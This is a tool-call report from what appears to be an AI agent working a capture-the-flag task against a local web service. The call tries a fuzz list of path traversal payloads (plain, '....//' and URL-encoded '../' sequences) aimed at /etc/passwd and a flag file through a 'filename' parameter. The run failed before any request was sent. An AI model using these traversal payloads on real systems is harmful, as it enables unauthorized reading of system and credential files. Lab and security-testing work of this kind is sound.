# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpNSKej8XUj6SnOdWhUzpKiolJ
- **Identifier**: test_resource_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: flag{
max-body-size: 4096
max-requests: 6
method: GET
query: {}
redirect-times: 3
runtime_id: e0b3d469-756e-4547-bfc4-6e4715fae1d6
timeout: 10
url: http://127.0.0.1:32817/resource?filename={{list(css/bootstrap.min.css|../../../../etc/passwd|....//....//....//....//etc/passwd|%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd|../../../etc/passwd|../../../flag|../../../flag.txt)}}
variables: {}
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 6. max-requests=6; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.[error] exec yakc with code failed: Panic Stack:
__yak_main__
505 |     if fuzztag {
 506 |         rows, renderErr = fuzz.RenderHTTPFields(fields, variables, maxRequests, requestCtx)
 507 |         if renderErr != nil {
 508 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 509 |         }
 510 |     }
 511 |     for _, row := range rows {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 6. max-requests=6; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/20_session_20261130_e0b3d/task_react-http12700132817looking_for_a_f-3MpNOT1z/tool_calls/3_do_http_request_test_resource_variants/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/20_session_20261130_e0b3d/task_react-http12700132817looking_for_a_f-3MpNOT1z/tool_calls/3_do_http_request_test_resource_variants/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/20_session_20261130_e0b3d/task_react-http12700132817looking_for_a_f-3MpNOT1z/tool_calls/3_do_http_request_test_resource_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/20_session_20261130_e0b3d/task_react-http12700132817looking_for_a_f-3MpNOT1z/tool_calls/3_do_http_request_test_resource_variants/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/20_session_20261130_e0b3d/task_react-http12700132817looking_for_a_f-3MpNOT1z/tool_calls/3_do_http_request_test_resource_variants/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/20_session_20261130_e0b3d/task_react-http12700132817looking_for_a_f-3MpNOT1z/tool_calls/3_do_http_request_test_resource_variants/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/20_session_20261130_e0b3d/task_react-http12700132817looking_for_a_f-3MpNOT1z/tool_calls/3_do_http_request_test_resource_variants/manifest.json)
